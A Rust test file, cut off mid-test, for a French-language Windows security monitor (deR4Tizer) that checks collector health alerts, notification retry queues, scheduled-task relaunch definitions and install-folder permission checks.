    assert!(s.observer(&sante_etats(&[], &[]), 0, 60).0.is_empty(), "pas de changement, rien");
    let (c, _) = s.observer(&sante_etats(&[JournalDns], &[]), 0, 90);
    assert_eq!(c, [crate::sante::Changement { collecte: "JournalDns", avant: "Active".into(), apres: "Indisponible".into(), raison: "lecture impossible".into(), instable: false }]);
    let e = crate::sante::evenement(&c[0]);
    assert_eq!((e.source.as_str(), e.type_.as_str(), e.niveau.as_str(), e.destination.as_str()), ("sante", "collecte", "Alerte", "JournalDns"));
    // Instable : 6 changements dans l'heure écrits, puis une ligne par heure
    let mut s = crate::sante::Sante::default();
    s.observer(&sante_etats(&[], &[]), 0, 0);
    let mut lignes = Vec::new();
    for k in 1..=20i64 {
        let (c, _) = s.observer(&sante_etats(if k % 2 == 1 { &[Extensions][..] } else { &[][..] }, &[]), 0, k * 60);
        lignes.extend(c.into_iter().map(|x| x.instable));
    }
    assert_eq!(lignes, [false, false, false, false, false, false, true], "6 lignes, puis une seule « instable » dans l'heure");
    let (c, _) = s.observer(&sante_etats(&[Extensions], &[]), 0, 7 * 60 + 3600);
    assert_eq!(c.len(), 1, "une ligne l'heure suivante");
    // Une heure sans changement : la collecte n'est plus « instable »
    let (c, _) = s.observer(&sante_etats(&[], &[]), 0, 7 * 60 + 2 * 3600 + 1);
    assert_eq!(c.iter().map(|x| x.instable).collect::<Vec<_>>(), [false], "redevenue stable");
}

#[test]
fn incidents_plafond_non_clos() {
    let mut s = crate::sante::Sante::default();
    let e = sante_etats(&[], &[]);
    assert!(s.observer(&e, 0, 0).1.is_empty());
    let (_, a) = s.observer(&e, 3, 30);
    assert_eq!(sante_regles(&a), [("SAN-012".to_string(), "Critique".to_string(), "suivi des incidents".to_string())]);
    assert!(a[0].raisons.starts_with("3 alerte(s)"));
    assert!(s.observer(&e, 50, 3600).1.is_empty(), "une fois par 24 h");
    assert_eq!(s.observer(&e, 50, 30 + 86_400).1.len(), 1);
    assert!(s.observer(&e, 50, 30 + 2 * 86_400).1.is_empty(), "rien de nouveau depuis le dernier constat");
}

#[test]
fn sante_jamais_adoucie_par_l_apprentissage() {
    let a = crate::commun::Alerte { regle: "SAN-001".into(), niveau: "Alerte".into(), destination: "Connexions".into(), ..Default::default() };
    assert!(crate::apprentissage::signal_fort(&a));
    let b = crate::commun::Alerte { regle: "RES-003".into(), niveau: "Alerte".into(), ..Default::default() };
    assert!(!crate::apprentissage::signal_fort(&b));
}

// ------------------------------------------------------------ phase 4, PR 4.4b : santé de la remontée

fn alerte_remontee(id: &str, niveau: &str, regle: &str) -> crate::commun::Alerte {
    crate::commun::Alerte { id: id.into(), niveau: niveau.into(), regle: regle.into(), ..Default::default() }
}

#[test]
fn remontee_echec_retentee_sans_doublon() {
    use crate::notifications::{a_retenter, FileReprise};
    let mut f = FileReprise::default();
    let lot = [alerte_remontee("a", "Critique", "INT-001"), alerte_remontee("b", "Alerte", "RES-003"), alerte_remontee("c", "Alerte", "SAN-001"),
               alerte_remontee("d", "Alerte", "SAN-004")];
    f.ajouter(&lot, 0);
    f.ajouter(&lot, 10);
    let ids: Vec<_> = f.entrees.iter().map(|r| r.alerte.id.as_str()).collect();
    assert_eq!(ids, ["a", "c"], "critique et SAN-* (sauf SAN-004), une seule fois chacune");
    assert!(!a_retenter(&alerte_remontee("x", "Info", "SAN-004")));
    assert!(f.dues(59).is_empty());
    assert_eq!(f.dues(60).len(), 2);
    f.resultat(&["a".into()], true, 60);
    assert_eq!(f.entrees.len(), 1, "remise : sortie de la file");
}

#[test]
fn remontee_calendrier_1_5_15_60() {
    use crate::notifications::FileReprise;
    let mut f = FileReprise::default();
    f.ajouter(&[alerte_remontee("a", "Critique", "")], 0);
    let mut essais = Vec::new();
    let mut t = 0;
    while essais.len() < 6 {
        t += 1;
        if !f.dues(t).is_empty() {
            essais.push(t);
            f.resultat(&["a".into()], false, t);
        }
    }
    assert_eq!(essais, [60, 360, 1260, 4860, 8460, 12060], "+1, +5, +15, +60 min, puis toutes les heures");
}

#[test]
fn remontee_file_bornee_100_24h() {
    use crate::notifications::{FileReprise, REPRISE_MAX};
    let mut f = FileReprise::default();
    let lot: Vec<_> = (0..REPRISE_MAX + 5).map(|k| alerte_remontee(&format!("a{k}"), "Critique", "")).collect();
    f.ajouter(&lot, 0);
    assert_eq!((f.entrees.len(), f.abandonnees), (REPRISE_MAX, 5));
    let ids: Vec<_> = f.entrees.iter().map(|r| r.alerte.id.clone()).collect();
    assert_eq!((ids[0].as_str(), ids[49].as_str(), ids[50].as_str(), ids[99].as_str()), ("a0", "a49", "a55", "a104"),
               "les 50 premières restent ; la seconde moitié tourne (S99-01)");
    assert_eq!(f.dues(86_399).len(), REPRISE_MAX);
    assert!(f.dues(86_400).is_empty(), "24 h au plus");
    assert_eq!((f.entrees.len(), f.abandonnees), (0, 5 + REPRISE_MAX as u64));
}

#[test]
fn remontee_remis_si_un_canal() {
    use crate::notifications::remis;
    assert!(remis(1, 0));
    assert!(remis(3, 2), "remis sur un canal : pas retenté (doublon sur ce canal)");
    assert!(!remis(2, 2));
    assert!(!remis(0, 0), "aucun canal tenté : non remis");
}

#[test]
fn sante_remontee_echec_1h() {
    let mut s = crate::sante::Sante::default();
    assert!(s.observer_remontee(Some(0), 3599).is_none());
    let a = s.observer_remontee(Some(0), 3600).unwrap();
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("SAN-004", "Alerte"));
    assert!(a.raisons.contains("depuis 60 min"), "{}", a.raisons);
    assert!(s.observer_remontee(Some(0), 7200).is_none(), "une fois par panne");
    assert!(s.observer_remontee(None, 7300).is_none(), "rétablie");
    assert!(s.observer_remontee(Some(8000), 11_600).is_some(), "nouvelle panne signalée");
}

#[test]
fn sante_remontee_non_configuree() {
    let mut s = crate::sante::Sante::default();
    for t in [0, 3600, 90_000] {
        assert!(s.observer_remontee(None, t).is_none());
    }
    assert_eq!(crate::notifications::echec_depuis(), None, "aucun échec sans remontée");
}

#[test]
fn battement_quotidien_apres_9h() {
    use crate::notifications::battement_du;
    assert!(!battement_du("", "2026-10-27 08:59:59"));
    assert!(battement_du("", "2026-10-27 09:00:00"));
    assert!(!battement_du("2026-10-27", "2026-10-27 18:00:00"), "un par jour");
    assert!(battement_du("2026-10-27", "2026-10-28 09:30:00"));
    assert!(!battement_du("", "illisible"));
    // Format de commun::maintenant
    let m = crate::commun::maintenant();
    assert!(m.get(..10).is_some() && m.get(11..13).is_some_and(|h| h.parse::<u32>().is_ok()), "{m}");
}

#[test]
fn battement_compteurs_seulement() {
    use crate::collectes::{Collecte, EtatPublie};
    let mut e = sante_etats(&[Collecte::JournalSecurite, Collecte::Extensions], &[Collecte::Sysmon]);
    e.iter_mut().find(|(c, _, _)| *c == Collecte::ListesMenaces).unwrap().1 = EtatPublie::Inconnue;
    let c = crate::sante::compteurs(&e, 4);
    assert_eq!((c.incidents_non_clos, c.collectes_indisponibles, c.critiques_indisponibles.clone()), (4, 3, vec!["JournalSecurite", "ListesMenaces"]));
    assert_eq!(c.collectes_actives, crate::collectes::TOUTES.len() - 4);
    let t = crate::notifications::texte_battement(&c, 2);
    assert_eq!(t, format!("deR4Tizer actif : 4 incident(s) non clos ; collectes : {} active(s), 3 indisponible(s) (critiques : JournalSecurite, ListesMenaces) ; 2 alerte(s) en attente de remontée.", c.collectes_actives));
}

// ------------------------------------------------------------ phase 4, PR 4.5a : santé de l'interface

fn interfaces_regles(a: &[crate::commun::Alerte]) -> Vec<(String, String)> {
    a.iter().map(|x| (x.regle.clone(), x.destination.clone())).collect()
}

#[test]
fn sante_interface_absente_15_min() {
    let mut i = crate::sante::Interfaces::default();
    assert!(i.observer(&[2], &[2], 0).1.is_empty());
    let (e, _) = i.observer(&[2], &[], 60);
    assert_eq!(e, [crate::sante::EvenementInterface { session: 2, texte: "interface disparue de la session 2".into(), niveau: "Alerte" }]);
    assert!(i.observer(&[2], &[], 60 + 899).1.is_empty(), "pas avant 15 min");
    let (_, a) = i.observer(&[2], &[], 60 + 900);
    assert_eq!(interfaces_regles(&a), [("SAN-010".to_string(), "session 2".to_string())]);
    assert_eq!(a[0].niveau, "Critique", "décision du mainteneur, 2026-10-31");
    assert!(a[0].raisons.contains("depuis 15 min") && a[0].raisons.contains("la surveillance et la remontée continuent"), "{}", a[0].raisons);
    assert!(i.observer(&[2], &[], 7200).1.is_empty(), "une fois par épisode et par 24 h");
    let ev = crate::sante::evenement_interface(&e[0]);
    assert_eq!((ev.source.as_str(), ev.type_.as_str(), ev.niveau.as_str(), ev.destination.as_str()), ("sante", "interface", "Alerte", "session 2"));
}

#[test]
fn sante_grace_ouverture_session() {
    let mut i = crate::sante::Interfaces::default();
    // Session vue sans interface : rien pendant le délai de grâce (5 min), puis 15 min d'absence
    assert!(i.observer(&[3], &[], 0).0.is_empty());
    assert!(i.observer(&[3], &[], 299).0.is_empty());
    let (e, a) = i.observer(&[3], &[], 300);
    assert_eq!((e.len(), a.len()), (1, 0), "absente après le délai de grâce, sans constat");
    assert!(i.observer(&[3], &[], 300 + 899).1.is_empty());
    assert_eq!(i.observer(&[3], &[], 1200).1.len(), 1, "SAN-010 à 20 min");
    // Interface lancée pendant le délai de grâce : rien
    let mut i = crate::sante::Interfaces::default();
    i.observer(&[4], &[], 0);
    let (e, a) = i.observer(&[4], &[4], 120);
    assert!(e.is_empty() && a.is_empty());
    assert!(i.observer(&[4], &[4], 5000).1.is_empty());
}

#[test]
fn sante_interface_trois_disparitions() {
    let mut i = crate::sante::Interfaces::default();
    let mut constats = Vec::new();
    for k in 0..3i64 {
        i.observer(&[1], &[1], k * 600);
        constats.extend(i.observer(&[1], &[], k * 600 + 60).1);
    }
    assert_eq!(interfaces_regles(&constats), [("SAN-011".to_string(), "session 1".to_string())]);
    assert_eq!(constats[0].niveau, "Alerte");
    assert!(constats[0].raisons.contains("3 fois en une heure"), "{}", constats[0].raisons);
}

#[test]
fn sante_interface_deux_disparitions() {
    let mut i = crate::sante::Interfaces::default();
    let mut constats = Vec::new();
    for k in 0..3i64 {
        i.observer(&[1], &[1], k * 1900);
        constats.extend(i.observer(&[1], &[], k * 1900 + 60).1);
    }
    assert!(constats.is_empty(), "deux disparitions par heure au plus : rien ({constats:?})", constats = interfaces_regles(&constats));
}

#[test]
fn sante_interface_retour_et_session_fermee() {
    let mut i = crate::sante::Interfaces::default();
    i.observer(&[5], &[5], 0);
    i.observer(&[5], &[], 10);
    assert_eq!(i.observer(&[5], &[], 910).1.len(), 1);
    let (e, _) = i.observer(&[5], &[5], 1000);
    assert_eq!(e[0].texte, "interface de nouveau présente dans la session 5");
    i.observer(&[5], &[], 1100);
    assert_eq!(i.observer(&[5], &[], 2000).1.len(), 1, "nouvel épisode, nouveau constat");
    // Session fermée puis rouverte sous le même numéro : repart de zéro (délai de grâce)
    i.observer(&[], &[], 2100);
    i.observer(&[5], &[], 2200);
    assert!(i.observer(&[5], &[], 2200 + 299 + 900).1.is_empty());
    assert_eq!(i.observer(&[5], &[], 2200 + 300 + 900).1.len(), 1, "session rouverte : nouveau délai, puis signalée");
    // Une autre session avec l'interface ne compte pas pour celle-ci
    let mut i = crate::sante::Interfaces::default();
    i.observer(&[6, 7], &[7], 0);
    assert_eq!(interfaces_regles(&i.observer(&[6, 7], &[7], 1200).1), [("SAN-010".to_string(), "session 6".to_string())]);
}

/// Audit de #100, S100-03 : la file de reprise n'est vidée que si les destinations changent
#[test]
fn remontee_destinations_seules_videent_la_file() {
    use crate::commun::ConfigNotifications;
    use crate::notifications::{destinations, Secrets};
    let c = ConfigNotifications { ntfy: true, smtp: true, smtp_serveur: "smtp.exemple.test".into(), smtp_port: 587, destinataires: "a@exemple.test".into(), ..Default::default() };
    let s = Secrets { ntfy_url: "https://ntfy.exemple.test/a".into(), ntfy_jeton: "j1".into(), smtp_mot_de_passe: "m1".into(), ..Default::default() };
    let base = destinations(&c, &s);
    // Mêmes destinations : niveau, plafond, jeton, mot de passe, adresse d'un canal coupé
    let c2 = ConfigNotifications { niveau_min: "Critique".into(), max_par_heure: 1, ..c.clone() };
    let s2 = Secrets { ntfy_jeton: "j2".into(), smtp_mot_de_passe: "m2".into(), teams_url: "https://teams.exemple.test/x".into(), ..s.clone() };
    assert_eq!(destinations(&c2, &s2), base);
    // Destinations changées
    assert_ne!(destinations(&c, &Secrets { ntfy_url: "https://ntfy.exemple.test/b".into(), ..s.clone() }), base);
    assert_ne!(destinations(&ConfigNotifications { teams: true, ..c.clone() }, &s), base);
    assert_ne!(destinations(&ConfigNotifications { ntfy: false, ..c.clone() }, &s), base);
    assert_ne!(destinations(&ConfigNotifications { destinataires: "b@exemple.test".into(), ..c.clone() }, &s), base);
    assert_ne!(destinations(&ConfigNotifications { smtp_serveur: "autre.exemple.test".into(), ..c.clone() }, &s), base);
    assert_ne!(destinations(&ConfigNotifications { smtp_securite: "STARTTLS".into(), ..c.clone() }, &s), base, "sécurité SMTP");
    assert_ne!(destinations(&ConfigNotifications { smtp_utilisateur: "autre".into(), ..c.clone() }, &s), base, "compte SMTP");
}

/// Relecture de #100 : la décision de vider la file, testée ; une lecture ratée ne la perd pas
#[test]
fn remontee_file_apres_reglages() {
    use crate::notifications::FileReprise;
    let mut f = FileReprise::default();
    f.ajouter(&[alerte_remontee("a", "Critique", "")], 0);
    let mut vers = "A".to_string();
    f.apres_reglages(&mut vers, Some("A".into()));
    assert_eq!((f.entrees.len(), f.abandonnees), (1, 0), "mêmes destinations : la file reste");
    f.apres_reglages(&mut vers, Some("B".into()));
    assert_eq!((f.entrees.len(), f.abandonnees, vers.as_str()), (0, 1, "B"), "changées : vidée et comptée");
    f.ajouter(&[alerte_remontee("b", "Critique", "")], 0);
    f.apres_reglages(&mut vers, None);
    assert_eq!((f.entrees.len(), f.abandonnees, vers.as_str()), (1, 1, "B"), "lecture ratée : la file et les destinations restent");
    f.apres_reglages(&mut vers, Some("B".into()));
    assert_eq!((f.entrees.len(), f.abandonnees), (1, 1), "retour aux mêmes destinations : la file reste");
    f.apres_reglages(&mut vers, None);
    f.apres_reglages(&mut vers, Some("C".into()));
    assert_eq!((f.entrees.len(), f.abandonnees, vers.as_str()), (0, 2, "C"), "changées pendant la panne de lecture : vidée au retour");
}

/// S100-05 : des réglages ne se perdent pas, même sans place dans la file des messages ; le dernier gagne
#[test]
fn remontee_derniers_reglages_dans_la_case() {
    use crate::commun::ConfigNotifications;
    let c = crate::notifications::CaseReglages::nouvelle();
    assert!(c.prendre().is_none());
    c.poser(ConfigNotifications { max_par_heure: 1, ..Default::default() });
    c.poser(ConfigNotifications { max_par_heure: 2, ..Default::default() });
    assert_eq!(c.prendre().map(|x| x.max_par_heure), Some(2));
    assert!(c.prendre().is_none(), "prise une seule fois");
}

/// S100-07 : fichier retiré ou illisible, la remontée s'arrête ; illisible, une seule fois (rien n'est réécrit à chaque
/// tour) ; redevenu lisible, rechargé ; modifié à la main, pas adopté
#[test]
fn remontee_secrets_a_recharger() {
    use crate::notifications::{secrets_a_recharger as r, Secrets};
    let m = Secrets { ntfy_url: "https://ntfy.exemple.test/a".into(), ..Default::default() };
    assert!(r(false, &m, Some(&Secrets::default())), "fichier retiré");
    // Le seul jeton ntfy retiré à la main (audit de #100, S100-12)
    let avec_jeton = Secrets { ntfy_jeton: "j".into(), ..m.clone() };
    assert!(r(false, &avec_jeton, Some(&m)), "jeton retiré");
    assert!(r(false, &m, None), "devenu illisible");
    assert!(!r(true, &Secrets::default(), None), "toujours illisible : rien");
    assert!(r(true, &Secrets::default(), Some(&m)), "redevenu lisible");
    assert!(!r(false, &m, Some(&m)), "inchangé");
    assert!(!r(false, &m, Some(&Secrets { ntfy_url: "https://autre.exemple.test/b".into(), ..Default::default() })), "modifié à la main : pas adopté");
    assert!(!r(false, &Secrets::default(), Some(&Secrets::default())), "jamais configuré");
}

/// Secrets gardés par la boucle : protection du dossier de données en échec, aucun n'est utilisé (comme avant)
#[test]
fn remontee_aucun_secret_si_protection_en_echec() {
    use crate::notifications::{secrets_pour_envoi, Secrets};
    let s = Secrets { ntfy_url: "https://ntfy.exemple.test/a".into(), smtp_mot_de_passe: "m".into(), ..Default::default() };
    assert_eq!(secrets_pour_envoi(false, &s).ntfy_url, s.ntfy_url);
    let v = secrets_pour_envoi(true, &s);
    assert!(v.ntfy_url.is_empty() && v.smtp_mot_de_passe.is_empty());
}

// ------------------------------------------------------------ phase 4, PR 4.5b : relance de l'interface

#[test]
fn relance_definition_de_la_tache() {
    let x = crate::relance::definition_tache(r"C:\Program Files\deR4Tizer & co\deR4Tizer.exe");
    assert!(x.contains(r"<Command>C:\Program Files\deR4Tizer &amp; co\deR4Tizer.exe</Command>"), "chemin échappé : {x}");
    assert!(x.contains("<Arguments>--cache --relance</Arguments>"));
    assert!(x.contains("<GroupId>S-1-5-32-545</GroupId><RunLevel>LeastPrivilege</RunLevel>"), "sans élévation, groupe Utilisateurs par son SID");
    assert!(!x.contains("HighestAvailable") && !x.contains("S-1-5-18"), "jamais SYSTEM ni élevée");
    assert!(x.contains("<LogonTrigger>") && x.contains("<Interval>PT5M</Interval>"), "ouverture de session et toutes les 5 min");
    assert!(x.contains("<ExecutionTimeLimit>PT0S</ExecutionTimeLimit>"), "sinon Windows fermerait l'interface au bout de 3 jours");
    assert!(x.contains("<MultipleInstancesPolicy>Parallel</MultipleInstancesPolicy>"), "une instance par session");
    assert!(x.contains("encoding=\"UTF-16\""));
    assert!(x.contains("<SecurityDescriptor>D:P(A;;FA;;;SY)(A;;FA;;;BA)(A;;FR;;;AU)</SecurityDescriptor>"), "droits explicites (S101-01), lecture seule pour les autres (S101-09)");
    assert!(x.contains("<AllowStartOnDemand>false</AllowStartOnDemand>"), "pas de lancement à la demande (S101-03)");
}

/// `LANCEMENT_SESSION=0` : une session sans interface n'a rien d'anormal, ni SAN-010 ni événement
#[test]
fn sante_interface_lancement_refuse_sans_constat() {
    use crate::sante::{sessions_attendues as a, Interfaces};
    assert_eq!(a(true, vec![1, 2]), [1, 2]);
    assert!(a(false, vec![1, 2]).is_empty());
    let mut i = Interfaces::default();
    for t in [0, 300, 1200, 90_000] {
        let (e, c) = i.observer(&a(false, vec![1]), &[], t);
        assert!(e.is_empty() && c.is_empty());
    }
}

/// S101-15 : un programme qui alterne arrêt et retour de l'interface ne fait pas plus de 3 critiques par session et par 24 h
#[test]
fn sante_interface_san010_plafonne() {
    use crate::sante::{Interfaces, MAX_SAN010_JOUR};
    let mut i = Interfaces::default();
    let (mut levés, mut plafond) = (0, 0);
    let mut t = 0;
    for _ in 0..8 {
        i.observer(&[1], &[1], t);
        t += 60;
        i.observer(&[1], &[], t);
        t += 900;
        let (e, a) = i.observer(&[1], &[], t);
        levés += a.iter().filter(|x| x.regle == "SAN-010").count();
        plafond += e.iter().filter(|x| x.texte.contains("plafond")).count();
        t += 60;
    }
    assert_eq!((levés, plafond), (MAX_SAN010_JOUR, 1));
    // Le dernier constat dit que le plafond est atteint (S101-19) ; les précédents non
    let mut i2 = Interfaces::default();
    let textes: Vec<String> = (0..MAX_SAN010_JOUR as i64).flat_map(|k| {
        let t0 = k * 2000;
        i2.observer(&[1], &[1], t0);
        i2.observer(&[1], &[], t0 + 60);
        i2.observer(&[1], &[], t0 + 960).1.into_iter().map(|a| a.raisons)
    }).collect();
    assert_eq!(textes.iter().map(|x| x.contains("plafond atteint")).collect::<Vec<_>>(), [false, false, true]);
    // Le lendemain, de nouveau
    i.observer(&[1], &[1], t + 86_400);
    i.observer(&[1], &[], t + 86_460);
    assert_eq!(i.observer(&[1], &[], t + 86_460 + 900).1.len(), 1);
}

/// D7 : seule l'absence de la valeur vaut refus du lancement
#[test]
fn relance_lecture_du_lancement_echec_ferme() {
    use crate::relance::decision_lancement as d;
    use std::io::{Error, ErrorKind};
    assert_eq!(d(Ok("x".into())), Ok(true));
    assert_eq!(d(Err(Error::from(ErrorKind::NotFound))), Ok(false));
    assert!(d(Err(Error::from(ErrorKind::PermissionDenied))).is_err());
}

/// S100-13, S100-18 : tant que les secrets sont illisibles, la file n'est pas envoyée (la boucle n'est pas exécutable en test :
/// contrôle du source)
#[test]
fn remontee_file_attend_les_secrets() {
    let s = include_str!("notifications.rs").replace("\r\n", "\n");
    assert!(s.contains("if !dues.is_empty() && !secrets_illisibles {"), "file envoyée malgré des secrets illisibles");
    assert!(s.contains("lire_secrets_verifie().ok_or_else("), "enregistrer_secrets : secrets illisibles non refusés");
}

/// S101-01 : relecture après la pose ; une tâche détournée (autre commande, autre compte, élevée) est refusée
#[test]
fn relance_relue_conforme() {
    use crate::relance::{definition_conforme as c, definition_tache};
    let i = r"C:\Program Files\deR4Tizer\deR4Tizer.exe";
    let x = definition_tache(i);
    assert!(c(&x, i));
    assert!(c(&x, &i.to_uppercase()), "sans tenir compte de la casse");
    assert!(c(&x.replace("<RunLevel>LeastPrivilege</RunLevel>", ""), i), "Windows omet la valeur par défaut à la relecture");
    assert!(!c(&x, r"C:\Temp\deR4Tizer.exe"), "autre commande");
    assert!(!c(&x.replace("--cache --relance", "--cache"), i));
    assert!(!c(&x.replace("LeastPrivilege", "HighestAvailable"), i), "élevée");
    assert!(!c(&x.replace("S-1-5-32-545", "S-1-5-21-1-2-3-1001"), i), "autre groupe");
    assert!(!c(&x.replace("<GroupId>S-1-5-32-545</GroupId>", "<GroupId>S-1-5-32-545</GroupId><UserId>x</UserId>"), i), "un compte");
}

#[test]
fn relance_droits_sans_ecriture_de_tiers() {
    use crate::natif::{Ace, Securite};
    use crate::protection::{sans_ecriture_de_tiers as d, SID_ADMINISTRATEURS, SID_SYSTEME};
    let complets = [SID_SYSTEME, SID_ADMINISTRATEURS];
    let s = |proprietaire: &str, aces: Vec<(&str, u32, bool)>, inconnue: bool| Securite {
        proprietaire: proprietaire.into(), protege: true, ace_inconnue: inconnue,
        aces: aces.into_iter().map(|(sid, masque, autorise)| Ace { sid: sid.into(), masque, autorise, heritage_seul: false }).collect(),
    };
    let lecture = 0x1200a9;
    assert!(d(&s(SID_SYSTEME, vec![(SID_SYSTEME, 0x1f01ff, true), ("S-1-5-11", lecture, true)], false), &complets).is_ok());
    assert!(d(&s("S-1-5-21-1-2-3-1001", vec![], false), &complets).is_err(), "propriétaire : le compte qui l'a créée");
    assert!(d(&s(SID_SYSTEME, vec![("S-1-5-21-1-2-3-1001", 0x1f01ff, true)], false), &complets).is_err(), "contrôle total à un tiers");
    assert!(d(&s(SID_SYSTEME, vec![("S-1-5-11", 0x2, true)], false), &complets).is_err(), "écriture à un tiers");
    assert!(d(&s(SID_SYSTEME, vec![("S-1-5-11", 0x1f01ff, false)], false), &complets).is_ok(), "refus : sans effet");
    assert!(d(&s(SID_SYSTEME, vec![], true), &complets).is_err(), "entrée inconnue");
}

/// Audit du 2026-11-23, A-4-1 : dossier d'installation (INSTALLFOLDER, propriété publique du MSI) que seuls SYSTEM, les
/// administrateurs et TrustedInstaller modifient ; sinon alerte critique INT-003 et mise à jour refusée
#[test]
fn audit_a_4_1_dossier_installation_protege() {
    use crate::natif::{Ace, Securite};
    use crate::protection::{installation_conforme as d, SID_ADMINISTRATEURS, SID_SYSTEME, SID_TRUSTED_INSTALLER};
    let s = |proprietaire: &str, aces: Vec<(&str, u32, bool)>, inconnue: bool| Securite {
        proprietaire: proprietaire.into(), protege: true, ace_inconnue: inconnue,
        aces: aces.into_iter().map(|(sid, masque, autorise)| Ace { sid: sid.into(), masque, autorise, heritage_seul: false }).collect(),
    };
    let (lecture, total) = (0x1200a9, 0x1f01ff);
    // Droits posés par le MSI : SYSTEM et administrateurs contrôle total, Utilisateurs lecture et exécution
    assert!(d(&s(SID_ADMINISTRATEURS, vec![(SID_SYSTEME, total, true), (SID_ADMINISTRATEURS, total, true), ("S-1-5-32-545", lecture, true)], false)).is_ok());
    // Héritage de Program Files (installation d'avant) : TrustedInstaller, CREATOR OWNER, paquets d'application en lecture
    assert!(d(&s(SID_TRUSTED_INSTALLER, vec![(SID_TRUSTED_INSTALLER, total, true), ("S-1-3-0", 0x1000_0000, true), ("S-1-15-2-1", 0xa000_0000, true)], false)).is_ok());
    assert!(d(&s("S-1-5-21-1-2-3-1001", vec![(SID_SYSTEME, total, true)], false)).is_err(), "propriétaire : un compte standard (dossier créé d'avance)");
    assert!(d(&s("", vec![], false)).is_err(), "propriétaire illisible");
    assert!(d(&s(SID_ADMINISTRATEURS, vec![("S-1-5-32-545", 0x2, true)], false)).is_err(), "Utilisateurs peuvent créer un fichier");
    assert!(d(&s(SID_ADMINISTRATEURS, vec![("S-1-5-11", 0x4, true)], false)).is_err(), "Utilisateurs authentifiés peuvent créer un dossier");
    assert!(d(&s(SID_ADMINISTRATEURS, vec![("S-1-1-0", 0x4000_0000, true)], false)).is_err(), "Tout le monde en écriture générique");
    assert!(d(&s(SID_ADMINISTRATEURS, vec![("S-1-5-21-1-2-3-1001", total, false)], false)).is_ok(), "refus : sans effet");
    assert!(d(&s(SID_ADMINISTRATEURS, vec![], true)).is_err(), "entrée inconnue");
    // S277-01 : dossiers parents, jusqu'à la racine du volume (renommer le dossier d'installation demande « supprimer un
    // enfant » sur son parent) ; entrées héritables seulement ignorées
    use crate::protection::parent_installation_conforme as pc;
    let s2 = |proprietaire: &str, aces: Vec<(&str, u32, bool)>| Securite {
        proprietaire: proprietaire.into(), protege: false, ace_inconnue: false,
        aces: aces.into_iter().map(|(sid, masque, heritage_seul)| Ace { sid: sid.into(), masque, autorise: true, heritage_seul }).collect(),
    };
    let (modifier, ga, grge) = (0x1301bf, 0x1000_0000, 0xa000_0000);
    let program_files = s2(SID_TRUSTED_INSTALLER, vec![(SID_TRUSTED_INSTALLER, total, false), (SID_TRUSTED_INSTALLER, ga, true), (SID_SYSTEME, modifier, false),
        (SID_SYSTEME, ga, true), (SID_ADMINISTRATEURS, modifier, false), (SID_ADMINISTRATEURS, ga, true), ("S-1-5-32-545", lecture, false), ("S-1-5-32-545", grge, true),
        ("S-1-3-0", ga, true), ("S-1-15-2-1", lecture, false), ("S-1-15-2-1", grge, true)]);
    assert!(pc(&program_files, false).is_ok(), "Program Files hérité : conforme");
    let racine = s2(SID_SYSTEME, vec![(SID_ADMINISTRATEURS, total, false), (SID_SYSTEME, total, false), ("S-1-5-32-545", lecture, false),
        ("S-1-5-11", 0x4, false), ("S-1-5-11", modifier, true), ("S-1-3-0", ga, true)]);
    assert!(pc(&racine, true).is_ok(), "racine C:\\ par défaut : conforme");
    assert!(pc(&racine, false).is_err(), "création de dossiers tolérée sur la racine seulement");
    let outils = s2(SID_ADMINISTRATEURS, vec![(SID_ADMINISTRATEURS, total, false), (SID_SYSTEME, total, false), ("S-1-5-11", modifier, false)]);
    assert!(pc(&outils, false).is_err(), "C:\\Outils hérité de la racine : Modifier pour Utilisateurs authentifiés");
    assert!(pc(&s2(SID_SYSTEME, vec![("S-1-5-11", 0x40, false)]), true).is_err(), "supprimer un enfant, même sur la racine");
    for m in [0x1_0000, 0x4_0000, 0x8_0000, 0x4000_0000, 0x2] {
        assert!(pc(&s2(SID_SYSTEME, vec![("S-1-5-32-545", m, false)]), false).is_err(), "masque {m:#x}");
    }
    assert!(pc(&s2("S-1-5-21-1-2-3-1001", vec![]), false).is_err(), "parent possédé par un compte standard : il peut réécrire les droits");
    assert!(pc(&Securite { ace_inconnue: true, ..s2(SID_SYSTEME, vec![]) }, true).is_err(), "entrée inconnue");
    // Sur ce poste (information) : racine et Program Files tels que Windows les rend
    for (chemin, r) in [("C:\\", true), ("C:\\Program Files", false)] {
        if let Some(s) = crate::natif::lire_securite(std::path::Path::new(chemin)) {
            println!("{chemin} : {:?} ; propriétaire {}", pc(&s, r), s.proprietaire);
        }
    }
    let a = crate::protection::alerte_installation("écriture accordée à S-1-5-32-545");
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("INT-003", "Critique"));
    // Branchements : relu au démarrage du fil de protection, et avant toute mise à jour (échec fermé)
    let p = include_str!("protection.rs");
    let i = p.find("pub fn demarrer(").unwrap();
    assert!(p[i..].find("verifier_installation()").unwrap() < p[i..].find("loop {").unwrap(), "relu avant la boucle");
    let v = &p[p.find("pub fn verifier_installation(").unwrap()..];
    assert!(v.contains("parent_installation_conforme(&s, racine)") && v.contains("securite_par_handle(p, true)?"), "parents relus par handle, échec fermé");
    let m = include_str!("maj.rs");
    let i = m.find("pub fn preparer_dossier_travail(").unwrap();
    assert!(m[i..].find("verifier_installation()").unwrap() < m[i..].find("creer_dossier_protege").unwrap(), "mise à jour refusée avant toute préparation");
}

/// La tâche cible notre exécutable, reconnu par son empreinte : pas de remarque de persistance ni d'interpréteur
#[test]
fn incident_tache_relance_sans_alerte_persistance() {
    let e = crate::commun::EntreeDemarrage {
        categorie: "Tâche planifiée".into(),
        nom: format!(r"\{}", crate::relance::NOM_TACHE),
        commande: r"C:\Program Files\deR4Tizer\deR4Tizer.exe --cache --relance".into(),
        cible: r"C:\Program Files\deR4Tizer\deR4Tizer.exe".into(),
        signataire: "deR4Tizer (empreinte)".into(),
        ..Default::default()
    };
    assert_eq!(crate::persistance::evaluer(&e), "");
}

/// Phase 6, PR 6.1, écart 1 de la politique : le niveau 3 tient à l'identité de la source, pas à la confiance ni au réglage
#[test]
fn politique_listes_restreintes_jamais_niveau_3() {
    use crate::menaces::menaces_sources_test as listes;
    use crate::tests::blocage_automatique;
    let bloquee = |m: &crate::menaces::Menaces, ip: &str| blocage_automatique(&m.chercher_ip(ip).expect("listée"), true, false, false);
    for source in ["FireHOL niveau 1", "ThreatView C2 Cobalt Strike", "ThreatView IP", "Emerging Threats (compromises)", "CINS Army", "IPsum (niveau 3)"] {
        let m = listes(&[("203.0.113.5", source), ("198.51.100.0/24", source), ("2001:db8:1::5", source), ("2001:db8:2::/48", source)]);
